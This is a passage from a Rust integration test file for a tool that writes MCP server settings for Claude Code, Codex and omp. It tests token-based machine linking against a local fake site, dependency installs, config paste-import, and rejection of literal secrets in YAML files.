        "Claude: http and sse with type, url, headers",
        cj["mcpServers"]["web"] == jp(r#"{"type":"http","url":"https://mcp.example.com/mcp?lang=en","headers":{"Authorization":"Bearer ${WEB_TOKEN}","X-Api-Key":"${WEB_API_KEY}","X-Plain":"v1"}}"#)
            && cj["mcpServers"]["events"]["type"].s() == "sse",
        &[&cjs],
    );
    // (#585 action 62) oauth_port: Claude Code's fixed OAuth callback port; a port not all digits is dropped
    t.w(&my("oa.yaml"), "type: http\nurl: https://o.example.com/mcp\noauth_port: 47621\n");
    t.w(&my("ob.yaml"), "type: http\nurl: https://o.example.com/mcp\noauth_port: 47x\n");
    t.w(&my("oc.yaml"), "type: http\nurl: https://o.example.com/mcp\noauth_port: 70000\n");
    t.w(&my("od.yaml"), "type: http\nurl: https://o.example.com/mcp\noauth_port: 04762\n");
    let oe = t.kit2(&["add", "mcp", "oa"]).err + &t.kit2(&["add", "mcp", "ob"]).err + &t.kit2(&["add", "mcp", "oc"]).err + &t.kit2(&["add", "mcp", "od"]).err;
    let cj2 = jf(&cjp);
    t.check(
        "Claude: http with oauth_port gets oauth.callbackPort (04762 as 4762), not a port (47x, 70000) none (#585)",
        cj2["mcpServers"]["oa"] == jp(r#"{"type":"http","url":"https://o.example.com/mcp","oauth":{"callbackPort":47621}}"#)
            && cj2["mcpServers"]["ob"] == jp(r#"{"type":"http","url":"https://o.example.com/mcp"}"#)
            && cj2["mcpServers"]["oc"] == jp(r#"{"type":"http","url":"https://o.example.com/mcp"}"#)
            && cj2["mcpServers"]["od"]["oauth"]["callbackPort"] == jp("4762"),
        &[&t.read(&cjp), &oe],
    );
    // (#679) headers_helper: Claude's headersHelper, ${HOME} made this home; Codex cannot run one: left out, said
    t.w(&my("oh.yaml"), "type: http\nurl: https://o.example.com/mcp\nheaders_helper: ${HOME}/bin/kit link header oh\n");
    let he = t.kit2(&["add", "mcp", "oh"]).err;
    let cj3 = jf(&cjp);
    let ct3 = t.read(&mh.join(".codex/config.toml"));
    t.check(
        "Claude: headers_helper gets headersHelper with ${HOME} filled; Codex leaves it out and says so (#679)",
        cj3["mcpServers"]["oh"]["headersHelper"].s() == format!("{}/bin/kit link header oh", mh.display())
            && !ct3.contains("mcp_servers.oh")
            && he.contains("headers_helper"),
        &[&t.read(&cjp), &ct3, &he],
    );
    // (#679) kit link: the machine key registered, every call after signed with it (the site verifies), the link waited
    // for, the tokens kept 600; header gives the access token, refreshed when near its end; revoked: the file gone, asked again
    let log = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
    let lp = link_site(mt.join("site"), mh.join(".config/agentkit/notes/pending"), log.clone());
    t.w(&my("lk.yaml"), &format!("type: http\nurl: http://127.0.0.1:{lp}/mcp\nheaders_helper: kit link header lk\nlink_scopes: [knowledge:read, classroom:read]\n"));
    let lo = t.kit(&["link", "lk"]);
    let ld = mh.join(".config/agentkit").join("secret").join("link");
    let tj = t.read(&ld.join("lk.json"));
    let calls = log.lock().unwrap().join(" | ");
    t.check(
        "kit link: registered (refused until jay opens it: said, tried again), every signed call verified, the yaml's scopes asked before the machine's yes (one Passkey for both), no answer, then a 502 page, a 503 in JSON, then pending, then the tokens kept, the machine id kept (#679, #825)",
        lo.rc == 0
            && lo.has("連上了")
            && lo.has("站長沒有開放登記")
            && tj.contains("\"access_token\":\"a1\"")
            && !calls.contains("bad")
            && calls.starts_with("POST /api/v1/auth/machines unsigned | POST /api/v1/auth/machines unsigned | asked ")
            // (#831) both of jay's steps asked by kit itself after the first refusal, taken back when linked
            && calls.contains("允許新機器登記") && calls.contains("指紋要是 SHA256:")
            // (#831, 12/21 jay away from the Mac) the window question opens the site's /links: pressed from the phone
            && calls.split(" | ").find(|c| c.starts_with("asked ")).is_some_and(|c| c.contains(&format!("http://127.0.0.1:{lp}/links")) && !c.contains(&format!("{lp}/links/"))) && !lo.has("掛不了題") && calls.contains("lk：knowledge:read, classroom:read")
            && !std::fs::read_dir(mh.join(".config/agentkit/notes/pending")).into_iter().flatten().flatten().any(|e| e.file_name().to_string_lossy().starts_with("link-open-"))
            && calls.contains("GET /api/v1/auth/machines/r9 ok")
            // (#492 action 449) the window open and the machine registered: the window question taken back, only his yes
            // for the machine asked, with its page
            && calls.split(" | ").find(|c| c.starts_with("approving ")).is_some_and(|c| !c.contains("link-open-") && c.contains(&format!("link-approve-127-0-0-1-{lp}=")) && c.contains("只剩核准") && c.contains(&format!("http://127.0.0.1:{lp}/links/r9")))
            && !std::fs::read_dir(mh.join(".config/agentkit/notes/pending")).into_iter().flatten().flatten().any(|e| e.file_name().to_string_lossy().starts_with("link-approve-"))
            // the link asked with the reg_id before jay's yes for the machine: his one Passkey takes both (the site queues it)
            && calls.find("POST /api/v1/auth/links ok").is_some_and(|i| calls.find("GET /api/v1/auth/machines/r9").is_some_and(|j| i < j))
            && !ld.join(format!("127.0.0.1_{lp}.reg")).exists()
            && t.read(&ld.join(format!("127.0.0.1_{lp}.id"))).trim() == "m9"
            && calls.matches("POST /api/v1/auth/links/token ok").count() == 5,
        &[&lo, &calls, &tj],
    );
    // (#831) the site gives no answer while kit waits for the machine's yes: kit gives up at its end, says why, and keeps
    // HOST.reg (dropped, the next kit link registers anew and the site says the key is taken)
    // (#831, t2j on 12952eb0) this machine's name long (110, so the question with its scopes is over 300 bytes; a Linux one is at most 64): the question for jay still fits kit pending's 300 bytes, the
    // scopes left out (the first link above, with the real short name, has them)
    let log2 = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
    let lp2 = link_site(mt.join("site2"), mh.join(".config/agentkit/notes/pending"), log2.clone());
    t.w(&mt.join("site2").join("drop"), "");
    let long = "h".repeat(110);
    t.w(&mb.join("hostname"), format!("#!/bin/sh\necho {long}\n"));
    exe(&mb.join("hostname"));
    t.w(&my("lk2.yaml"), &format!("type: http\nurl: http://127.0.0.1:{lp2}/mcp\nheaders_helper: kit link header lk2\nlink_scopes: [knowledge:read, classroom:read]\n"));
    t.env("KIT_LINK_WAIT", "6");
    let lo2 = t.kit(&["link", "lk2"]);
    t.env("KIT_LINK_WAIT", "");
    let _ = std::fs::remove_file(mb.join("hostname"));
    let calls2 = log2.lock().unwrap().join(" | ");
    t.check(
        "kit link: a 110-letter host name: the question still hung (the scopes left out to fit 300 bytes), no 掛不了題 (#831)",
        calls2.contains(&format!("要你按：{long} 要連 ")) && calls2.contains("指紋要是 SHA256:") && !calls2.contains("（lk2：") && !lo2.has("掛不了題"),
        &[&lo2, &calls2],
    );
    t.check(
        "kit link: no answer while waiting for the machine's yes: given up, the reason said, HOST.reg kept for the next try (#831)",
        lo2.rc != 0 && lo2.has("連不上") && t.read(&ld.join(format!("127.0.0.1_{lp2}.reg"))).trim() == "r9" && !ld.join(format!("127.0.0.1_{lp2}.id")).exists(),
        &[&lo2],
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let m = |p: &Path| std::fs::metadata(p).map(|x| x.permissions().mode() & 0o777).unwrap_or(0);
        t.check("kit link: lk.json 600, the machine key 600, its folder 700", (m(&ld.join("lk.json")), m(&ld.join("machine")), m(&ld)) == (0o600, 0o600, 0o700), &[]);
    }
    let h1 = t.kit2(&["link", "header", "lk"]);
    let tj2 = t.read(&ld.join("lk.json"));
    t.check(
        "kit link header: near its end, refreshed first (r1 -> a2), the Authorization JSON on stdout alone",
        h1.rc == 0 && h1.out.trim() == r#"{"Authorization":"Bearer a2"}"# && tj2.contains("\"refresh_token\":\"r2\"") && !h1.err.contains("a2"),
        &[&h1.out, &h1.err, &tj2],
    );
    let h2 = t.kit2(&["link", "header", "lk"]);
    let h3 = t.kit2(&["link", "header", "lk"]);
    std::thread::sleep(std::time::Duration::from_millis(500));
    let asks = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
    t.check(
        "kit link header: revoked (jay stopped it): the pair gone, lk.stopped, nothing on stdout, exit 1, not asked again by itself (t10v: a tired yes would undo it), kit link lk by hand said",
        h2.rc == 1 && h2.out.is_empty() && !ld.join("lk.json").exists() && ld.join("lk.stopped").exists() && h2.err.contains("kit link lk")
            && h3.rc == 1 && h3.out.is_empty() && h3.err.contains("中止") && asks == 1,
        &[&h2.out, &h2.err, &h3.err, &asks.to_string()],
    );
    // two asks for one name at once (a cell's headers_helper and a loop, 12/19: two links sent, one pair kept): one link
    t.w(&my("lk2.yaml"), &format!("type: http\nurl: http://127.0.0.1:{lp}/mcp\nlink_scopes: [knowledge:read, classroom:read]\n"));
    let n0 = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
    let two = t.run("sh", &["-c", r#""$0" link lk2 & "$0" link lk2; wait"#, &t.kit_exe().to_string_lossy()]);
    let n1 = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
    t.check(
        "kit link: the same name asked twice at once: one link asked, the second waits and finds it kept",
        n1 - n0 == 1 && two.has("lk2 連上了") && two.has("lk2 已經連上了") && t.read(&ld.join("lk2.json")).contains("access_token"),
        &[&two, &(n1 - n0).to_string()],
    );
    // (#693) its folder not written to (an agent's sandbox): says so, not that it asked
    std::fs::create_dir_all(ld.join("lk9.asking")).unwrap();
    let h9 = t.kit2(&["link", "header", "lk9"]);
    t.check("kit link header: none here and it cannot ask: said as it is", h9.rc == 1 && h9.out.is_empty() && h9.err.contains("請求沒有送出") && !h9.err.contains("已送出請求"), &[&h9.out, &h9.err]);
    // (#829) the pair kept has fewer scopes than the yaml asks (the role's link grew: 12/21 editor-fin had no knowledge:write):
    // header still gives it, and asks a new link in the background at once, its question for jay hung with the site's page
    // one tap away; the new pair (its scope kept) replaces the old, the question taken back; kit link then finds it whole
    let (lk2, pend) = (ld.join("lk2.json"), mh.join(".config/agentkit/notes/pending"));
    t.w(&lk2, r#"{"access_token":"old","refresh_token":"rold","expires_at":9999999999,"scope":"knowledge:read"}"#);
    let n0 = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
    let h = t.kit2(&["link", "header", "lk2"]);
    let lq = || std::fs::read_dir(&pend).into_iter().flatten().flatten().find(|e| e.file_name().to_string_lossy().starts_with("link-ok-lk2"));
    let mut q = String::new();
    for _ in 0..100 {
        if let Some(e) = lq() {
            q = std::fs::read_to_string(e.path()).unwrap_or_default();
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    for _ in 0..150 {
        if t.read(&lk2).contains("classroom:read") && lq().is_none() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    let (tj3, n1) = (t.read(&lk2), log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count());
    let again = t.kit(&["link", "lk2"]);
    t.check(
        "kit link header: the kept pair lacks a scope the yaml asks: still given, a new link asked in the background, jay's question hung with the site's /links/ID, the new pair (its scope) kept, the question taken back (#829)",
        h.rc == 0
            && h.out.trim() == r#"{"Authorization":"Bearer old"}"#
            && h.err.contains("少了 classroom:read")
            && q.contains("lk2 要連結") && q.contains(&format!("http://127.0.0.1:{lp}/links/l9"))
            && tj3.contains("\"access_token\":\"a1\"") && tj3.contains("\"scope\":\"knowledge:read classroom:read\"")
            && lq().is_none()
            && n1 - n0 == 1
            && again.has("lk2 已經連上了"),
        &[&h.out, &h.err, &q, &tj3, &(n1 - n0).to_string(), &again],
    );
    // (#829, t2j on 8c2db769) jay says no to the larger set: lk2.declined, and header does not ask it again by itself (a tired
    // yes would undo his no); kit link lk2 by hand asks again, and the mark is gone once linked
    t.w(&mt.join("site").join("deny"), "");
    t.w(&lk2, r#"{"access_token":"old","refresh_token":"rold","expires_at":9999999999,"scope":"knowledge:read"}"#);
    let n2 = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
    let h4 = t.kit2(&["link", "header", "lk2"]);
    for _ in 0..150 {
        if t.read(&ld.join("lk2.declined")).contains("refused") && lq().is_none() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    let dec = t.read(&ld.join("lk2.declined"));
    let h5 = t.kit2(&["link", "header", "lk2"]);
    std::thread::sleep(std::time::Duration::from_millis(500));
    let n3 = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
    let _ = std::fs::remove_file(mt.join("site").join("deny"));
    let by_hand = t.kit(&["link", "lk2"]);
    t.check(
        "kit link: jay said no to the larger set: lk2.declined (the set, refused), the old pair still given, header asks no more and says kit link lk2 by hand; by hand it asks again, linked, the mark gone (#829)",
        h4.rc == 0 && dec.starts_with("classroom:read knowledge:read\trefused\t")
            && h5.rc == 0 && h5.out.trim() == r#"{"Authorization":"Bearer old"}"# && h5.err.contains("手動跑 kit link lk2")
            && n3 - n2 == 1 && lq().is_none()
            && by_hand.rc == 0 && by_hand.has("lk2 連上了") && !ld.join("lk2.declined").exists() && t.read(&lk2).contains("classroom:read"),
        &[&h4.err, &dec, &h5.out, &h5.err, &(n3 - n2).to_string(), &by_hand],
    );
    // (#829, t2j on e30cf621) a set the site gives no tier for (HTTP 400), and a link that came back still short: both refused,
    // not later (asked again they get the same), so header asks neither again by itself
    let site_d = mt.join("site");
    let refused = |t: &mut Ctx, mark: &str| {
        t.w(&lk2, r#"{"access_token":"old","refresh_token":"rold","expires_at":9999999999,"scope":"knowledge:read"}"#);
        t.w(&site_d.join(mark), "");
        let o = t.kit(&["link", "lk2"]);
        let _ = std::fs::remove_file(site_d.join(mark));
        let dec = t.read(&ld.join("lk2.declined"));
        let n0 = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
        let h = t.kit2(&["link", "header", "lk2"]);
        std::thread::sleep(std::time::Duration::from_millis(500));
        let n1 = log.lock().unwrap().iter().filter(|x| x.starts_with("POST /api/v1/auth/links ")).count();
        let _ = std::fs::remove_file(ld.join("lk2.declined"));
        (o, dec, h, n1 - n0)
    };
    let (o4, dec4, h6, n4) = refused(t, "no-tier");
    t.check(
        "kit link: the site takes no link for the set (HTTP 400): lk2.declined refused, the old pair still given, header asks it no more (#829)",
        o4.rc == 1 && o4.has("HTTP 400") && dec4.starts_with("classroom:read knowledge:read\trefused\t")
            && h6.rc == 0 && h6.out.trim() == r#"{"Authorization":"Bearer old"}"# && h6.err.contains("手動跑 kit link lk2") && n4 == 0,
        &[&o4, &dec4, &h6.out, &h6.err, &n4.to_string()],
    );
    let (o5, dec5, h7, n5) = refused(t, "short");
    t.check(
        "kit link: linked, but the site gave fewer scopes than asked: the new pair kept, lk2.declined refused, header asks it no more (#829)",
        o5.rc == 1 && o5.has("給的少了 classroom:read") && dec5.starts_with("classroom:read knowledge:read\trefused\t")
            && h7.rc == 0 && h7.out.trim() == r#"{"Authorization":"Bearer a3"}"# && h7.err.contains("手動跑 kit link lk2") && n5 == 0,
        &[&o5, &dec5, &h7.out, &h7.err, &n5.to_string()],
    );
    let o = t.kit(&["link", "bad/name"]);
    t.check("kit link: a name not letters, digits, - or _: the usage, exit 2", o.rc == 2, &[&o]);
    let om = jf(&mh.join(".omp/agent/mcp.json"));
    t.check("omp: the same JSON", om["mcpServers"]["web"]["type"].s() == "http" && om["mcpServers"]["web"]["headers"]["Authorization"].s() == "Bearer ${WEB_TOKEN}", &[]);
    let ctp = mh.join(".codex/config.toml");
    let ct = t.read(&ctp);
    t.check(
        "Codex http: url, bearer_token_env_var, env_http_headers, http_headers",
        line(&ct, "[mcp_servers.web]")
            && line(&ct, "url = \"https://mcp.example.com/mcp?lang=en\"")
            && line(&ct, "bearer_token_env_var = \"WEB_TOKEN\"")
            && line(&ct, "env_http_headers = { X-Api-Key = \"WEB_API_KEY\" }")
            && line(&ct, "http_headers = { X-Plain = \"v1\" }"),
        &[&ct],
    );
    t.check(
        "Codex: a ${VAR} in the url is left out (Codex does not expand it), said once; Claude has it",
        !ct.contains("mcp_servers.q") && add_err.contains('q') && cj["mcpServers"]["q"]["url"].s() == "https://q.example.com/mcp?token=${Q_TOKEN}",
        &[&ct, &add_err],
    );
    t.check(
        "Codex stdio: an env that is ${ITSELF} -> env_vars",
        line(&ct, "env_vars = [\"GITHUB_PERSONAL_ACCESS_TOKEN\"]") && line(&ct, "env_vars = [\"DOCS_TOKEN\"]") && line(&ct, "LOG_LEVEL = \"info\""),
        &[&ct],
    );
    t.check("Codex: no SSE (left out, said once)", !ct.contains("mcp_servers.events") && add_err.contains("Codex 不能用 SSE 的 MCP：events"), &[&ct, &add_err]);
    // (python3's tomllib, as the old step: only where there is one; a TOML reader is not worth writing here)
    let py = |a: &[&str]| std::process::Command::new("python3").args(a).output().is_ok_and(|o| o.status.success());
    if py(&["-c", "import tomllib"]) {
        t.check(
            "Codex: the block is valid TOML",
            py(&["-c", "import tomllib,sys;d=tomllib.load(open(sys.argv[1],\"rb\"))[\"mcp_servers\"];assert d[\"web\"][\"http_headers\"]=={\"X-Plain\":\"v1\"} and d[\"web\"][\"bearer_token_env_var\"]==\"WEB_TOKEN\" and d[\"github-server\"][\"env_vars\"]==[\"GITHUB_PERSONAL_ACCESS_TOKEN\"]", &ps(&ctp)]),
            &[&ct],
        );
    }
    let o = t.kit(&["sync"]);
    let st = t.read(&mh.join(".config/agentkit/state.tsv"));
    t.check("sync: a variable this machine has not set is told once", !o.has("WEB_TOKEN") && st.contains("var:WEB_TOKEN"), &[&o, &st]);
    let o = t.kit_out(&["list", "--json"]);
    let d = jp(&so(&o));
    let (g, w) = (item(&d, "github-server"), item(&d, "web"));
    t.check(
        "list --json: mcp type, vars, needs, packages (not installed)",
        g["type"].s() == "stdio"
            && g["vars"] == jp(r#"[{"name":"GITHUB_PERSONAL_ACCESS_TOKEN","set":false}]"#)
            && g["needs"].arr().iter().map(|n| n["tool"].s()).collect::<Vec<_>>() == ["node"]
            && g["packages"][0]["package"].s() == "@modelcontextprotocol/server-github"
            && g["packages"][0]["version"].s() == "9.8.7"
            && g["packages"][0]["ok"] == J::Bool(false)
            && w["type"].s() == "http"
            && w["packages"] == jp("[]")
            && item(&d, "docs")["packages"] == jp("[]"),
        &[&o],
    );
    let o = t.kit(&["list"]);
    t.check(
        "list: an MCP downloaded at each start says how to install it",
        o.has("mcp:github-server 每次啟動時下載 @modelcontextprotocol/server-github（先裝好：kit install-deps mcp github-server）"),
        &[&o],
    );

    // install-deps mcp: npm (fake), then each tool runs the installed copy
    let o = t.kit(&["install-deps", "mcp", "github-server"]);
    let md = mh.join(".config/agentkit/mcp-deps/github-server");
    let nl = npm_log();
    let pj = t.read(&md.join(".kit-src/package.json"));
    let cli = md.join("node_modules/@modelcontextprotocol/server-github/dist/cli.js");
    t.check(
        "install-deps mcp (npm): in kit's mcp-deps, --ignore-scripts, the pinned version",
        o.rc == 0 && nl.contains("install --ignore-scripts --omit=dev --no-audit --no-fund") && pj.contains("\"@modelcontextprotocol/server-github\": \"9.8.7\"") && cli.is_file(),
        &[&o, &nl, &pj],
    );
    let cj = jf(&cjp);
    let cjs = t.read(&cjp);
    let g = &cj["mcpServers"]["github-server"];
    t.check("installed: Claude runs node with the package's bin, its own args kept", g["command"].s() == "node" && g["args"] == J::Arr(vec![J::Str(ps(&cli))]), &[&cjs]);
    let ct = t.read(&ctp);
    t.check("installed: Codex too", line(&ct, "command = \"node\""), &[&ct]);
    let o = t.kit(&["install-deps", "mcp", "ctx"]);
    let mp = mh.join(".config/agentkit/mcp-deps/ctx");
    let req = t.read(&mp.join(".kit-src/requirements.txt"));
    let pip = t.read(&mt.join("pip.log"));
    let cj = jf(&cjp);
    let c = &cj["mcpServers"]["ctx"];
    t.check(
        "install-deps mcp (pip): a venv, the pinned version, then the tools run its program",
        o.rc == 0 && req.trim_end_matches('\n') == "ctx-srv==3.1.4" && pip.contains("only-binary=:all:") && c["command"].s() == ps(&mp.join("venv/bin/ctx")) && c["args"] == jp(r#"["--verbose"]"#),
        &[&o, &req, &pip],
    );
    let o = t.kit(&["install-deps", "mcp", "docs"]);
    t.check("install-deps mcp: nothing to install", o.rc == 0 && o.has("不用另外裝套件"), &[&o]);
    let o = t.kit_out(&["list", "--json"]);
    let d = jp(&so(&o));
    t.check(
        "list --json: installed -> ok",
        item(&d, "github-server")["packages"][0]["ok"] == J::Bool(true) && item(&d, "ctx")["packages"][0]["ok"] == J::Bool(true),
        &[&o],
    );

    // kit run --tool codex: the http server inline
    t.w(&ms.join("agents/webby.md"), "---\nname: webby\ndescription: x\nmcp: [web, events]\n---\nx\n");
    t.env("KIT_DRY_RUN", "1");
    let o = t.kit(&["run", "webby", "--tool", "codex"]);
    t.unenv("KIT_DRY_RUN");
    t.check(
        "kit run --tool codex: an http server inline (url, bearer_token_env_var, env_http_headers); no SSE",
        o.has("mcp_servers.web={url=\"https://mcp.example.com/mcp?lang=en\", bearer_token_env_var=\"WEB_TOKEN\"") && o.has("env_http_headers={ X-Api-Key = \"WEB_API_KEY\" }") && !o.has("mcp_servers.events="),
        &[&o],
    );
    t.check("the secrets are in no file kit wrote", !holds(&[&mh, &ms], &[s1, s2, s3, s4]), &[]);
    let o = t.kit(&["new", "mcp", "skel"]);
    let y = t.read(&my("skel.yaml"));
    let c = t.kit(&["check", &msp]);
    t.check(
        "the skeleton shows both forms",
        o.rc == 0 && line(&y, "command: （啟動 MCP server 的程式，例如 npx 或 uvx）") && line(&y, "# type: http          # 或 sse") && c.rc == 0,
        &[&o, &y, &c],
    );
    let _ = std::fs::remove_file(my("skel.yaml"));
    t.unenv("KIT_PYPI_URL");
}
/// list --json's item named N (the last one, as python's {x["name"]: x})
fn item<'a>(d: &'a J, n: &str) -> &'a J {
    static BAD: J = J::Bad;
    d["items"].arr().iter().rev().find(|x| x["name"].s() == n).unwrap_or(&BAD)
}

// ---------- Windows (tests/ps/mcp.ps1; its steps under if (-not $OnWindows) were for PowerShell on Linux and macOS, which
// the half above covers) ----------
fn win(t: &mut Ctx) {
    let (s1, s2, s3) = (s1(), s2(), s3());
    t.set_home("home-mcp");
    let h = t.home();
    let ms = t.dir().join("mcpsrc");
    t.w(&ms.join("kit.yaml"), "name: msrc\n");
    for d in [h.join(".codex"), h.join(".omp/agent")] {
        std::fs::create_dir_all(&d).unwrap();
    }
    let msp = ps(&ms);
    t.kit(&["init", &msp]);
    let dd = t.dir();
    let f = |n: &str| ps(&dd.join(n));
    let my = |n: &str| ms.join("mcp").join(n);
    t.w(
        &dd.join("m1.json"),
        &format!("{{\"mcpServers\": {{\"GitHub Server\": {{\"command\": \"npx\", \"args\": [\"-y\", \"@modelcontextprotocol/server-github@1.2.3\"], \"env\": {{\"GITHUB_PERSONAL_ACCESS_TOKEN\": \"{s1}\", \"LOG_LEVEL\": \"info\"}}}},\n \"web\": {{\"type\": \"http\", \"url\": \"https://mcp.example.com/mcp\", \"headers\": {{\"Authorization\": \"Bearer {s2}\", \"X-Api-Key\": \"{s3}\", \"X-Plain\": \"v1\"}}}}}}}}\n"),
    );
    let m1 = f("m1.json");
    let o = t.kit_out(&["new", "mcp", "--config", &m1, "--look"]);
    let out = so(&o);
    t.check(
        "mcp paste: several servers -> several_servers with their names",
        o.rc != 0 && out.contains("\"code\": \"several_servers\"") && out.contains("\"servers\": [\"GitHub Server\", \"web\"]"),
        &[&o],
    );
    let o = t.kit_out(&["new", "mcp", "nope", "--config", &m1, "--look"]);
    t.check("mcp paste: a name not in it -> not_found", o.rc != 0 && so(&o).contains("\"code\": \"not_found\""), &[&o]);
    let o = t.kit_out(&["new", "mcp", "github-server", "--config", &m1, "--look"]);
    let (out, lk) = (so(&o), jp(&so(&o)));
    t.check(
        "mcp paste --look: one line; name, type, the secret by its variable, the package; nothing written",
        o.rc == 0
            && one_line(&out)
            && lk["name"].s() == "github-server"
            && lk["type"].s() == "stdio"
            && lk["secrets"][0]["var"].s() == "GITHUB_PERSONAL_ACCESS_TOKEN"
            && lk["secrets"][0]["where"].s() == "env.GITHUB_PERSONAL_ACCESS_TOKEN"
            && lk["packages"][0]["version"].s() == "1.2.3"
            && lk["requires"].arr().iter().any(|x| x.s() == "node")
            && !ms.join("mcp").exists(),
        &[&out],
    );
    let o = t.kit(&["new", "mcp", "github-server", "--config", &m1]);
    let y = t.read(&my("github-server.yaml"));
    t.check(
        "mcp paste: writes the yaml with ${VAR}, says the variable",
        o.rc == 0 && o.has("${GITHUB_PERSONAL_ACCESS_TOKEN}") && y.contains("  GITHUB_PERSONAL_ACCESS_TOKEN: ${GITHUB_PERSONAL_ACCESS_TOKEN}\n"),
        &[&o, &y],
    );
    let o = t.kit(&["new", "mcp", "web", "--config", &m1]);
    let y = t.read(&my("web.yaml"));
    t.check(
        "mcp paste http: type, secret headers as ${VAR}",
        o.rc == 0 && y.contains("type: http\n") && y.contains("  Authorization: \"Bearer ${WEB_TOKEN}\"\n") && y.contains("  X-Api-Key: ${WEB_API_KEY}\n") && y.contains("  X-Plain: v1\n"),
        &[&o, &y],
    );
    let o = t.kit_out(&["new", "mcp", "web", "--config", &m1, "--look"]);
    t.check("mcp paste --look: a name already there says exists", o.rc == 0 && so(&o).contains("\"exists\": true"), &[&o]);
    t.w(&t.dir().join("m2.txt"), &format!("claude mcp add --transport sse -s user events https://events.example.com/sse `\n  -H \"X-Api-Key: {s3}\"\n"));
    let o = t.kit(&["new", "mcp", "--config", &f("m2.txt")]);
    let y = t.read(&my("events.yaml"));
    t.check(
        "mcp paste claude mcp add (sse, -H, a PowerShell line continued with a backtick)",
        o.rc == 0 && y.contains("type: sse\n") && y.contains("  X-Api-Key: ${EVENTS_API_KEY}\n"),
        &[&o, &y],
    );
    t.w(&t.dir().join("m3.txt"), "codex mcp add docs --env DOCS_TOKEN=$env:DOCS_TOKEN -- node C:\\tools\\docs.js\n");
    let o = t.kit(&["new", "mcp", "--config", &f("m3.txt")]);
    let y = t.read(&my("docs.yaml"));
    t.check(
        "mcp paste codex mcp add: $env:X becomes ${X}, a Windows path kept",
        o.rc == 0 && y.contains("  DOCS_TOKEN: ${DOCS_TOKEN}\n") && y.contains("C:\\tools\\docs.js"),
        &[&o, &y],
    );
    t.w(&t.dir().join("m4.toml"), "# Codex\n[mcp_servers.remote]\nurl = \"https://r.example.com/mcp\"\nbearer_token_env_var = \"R_TOKEN\"\nhttp_headers = { \"X-Team\" = \"a\" }\n");
    let o = t.kit(&["new", "mcp", "--config", &f("m4.toml")]);
    let y = t.read(&my("remote.yaml"));
    t.check(
        "mcp paste Codex config.toml: bearer_token_env_var -> Authorization: Bearer ${VAR}",
        o.rc == 0 && y.contains("  Authorization: \"Bearer ${R_TOKEN}\"\n") && y.contains("  X-Team: a\n"),
        &[&o, &y],
    );
    t.w(&t.dir().join("m5.json"), "{\"x\": {\"command\": \"a\",");
    let o = t.kit_out(&["new", "mcp", "--config", &f("m5.json"), "--look"]);
    t.check("mcp paste: not JSON -> bad_config", o.rc != 0 && so(&o).contains("\"code\": \"bad_config\""), &[&o]);
    t.w(&t.dir().join("m6.json"), "{\"command\": \"docker\", \"args\": [\"run\", \"-i\", \"img\"]}\n");
    let m6 = f("m6.json");
    let o = t.kit_out(&["new", "mcp", "--config", &m6, "--look"]);
    t.check("mcp paste: a bare object without a name -> no_name", o.rc != 0 && so(&o).contains("\"code\": \"no_name\""), &[&o]);
    let o = t.kit(&["check", &msp]);
    t.check("mcp check: the pasted ones pass", o.rc == 0, &[&o]);
    let leak = my("leak.yaml");
    t.w(&leak, &format!("command: x\nenv:\n  API_TOKEN: {s3}\n"));
    let o = t.kit(&["check", &msp]);
    t.check("mcp check: a literal secret fails, the value is not printed", o.rc != 0 && o.has("env.API_TOKEN 看起來是密碼或 token") && !o.has(&s3), &[&o]);
    t.w(&leak, &format!("command: x\nenv:\n  DB_PASS: {s3}\n  MYSQL_PWD: x{s3}\n"));
    let o = t.kit(&["check", &msp]);
    t.check(
        "mcp check: DB_PASS, MYSQL_PWD written in the yaml fail",
        o.rc != 0 && o.has("env.DB_PASS 看起來是密碼或 token") && o.has("env.MYSQL_PWD 看起來是密碼或 token") && !o.has(&s3),
        &[&o],
    );
    t.w(&leak, &format!("command: x\nenv:\n  API_TOKEN: ${{API_TOKEN:-{s3}}}\n  LOG: ${{LOG:-info}}\n"));
    let o = t.kit(&["check", &msp]);
    t.check(
        "mcp check: a secret as the default of ${VAR:-…} fails (a plain default does not)",
        o.rc != 0 && o.has("env.API_TOKEN 看起來是密碼或 token") && !o.has("env.LOG") && !o.has(&s3),
        &[&o],
    );
    let args_leak = format!("command: x\nargs: [--workspace=AcmeCorpProduction2024, \"--id={s3}\", --path=WorkspaceAcme2024Main]\n");
    t.w(&leak, &args_leak);
    let o = t.kit(&["check", &msp]);
    t.check("mcp check: a long random value fails, words do not", o.rc != 0 && o.has("args[2] 看起來是密碼或 token") && !o.has("args[1]") && !o.has("args[3]"), &[&o]);
    t.w(&leak, &format!("{args_leak}not_secret: [\"args[2]\"]\n"));
    let o = t.kit(&["check", &msp]);
    t.check("mcp check: not_secret: [args[2]] lets it pass", o.rc == 0, &[&o]);
    let _ = std::fs::remove_file(&leak);
    t.w(
        &t.dir().join("m8.json"),
        &format!("{{\"1Password\": {{\"command\": \"x\", \"env\": {{\"DB_PASS\": \"{s3}\", \"API_TOKEN\": \"${{API_TOKEN:-{s1}}}\", \"LOG\": \"${{LOG_LEVEL:-info}}\"}}, \"args\": [\"--workspace=AcmeCorpProduction2024\", \"--key={s3}\"]}}}}\n"),
    );
    let o = t.kit_out(&["new", "mcp", "--config", &f("m8.json"), "--look"]);
    let lk = jp(&so(&o));
    let sec: Vec<String> = lk["secrets"].arr().iter().map(|x| format!("{}={}", x["where"].s(), x["var"].s())).collect();
    t.check(
        "mcp paste: DB_PASS and a secret default ${VAR:-…} become ${VAR}; a name starting with a digit gets MCP_; words stay",
        o.rc == 0
            && lk["name"].s() == "1password"
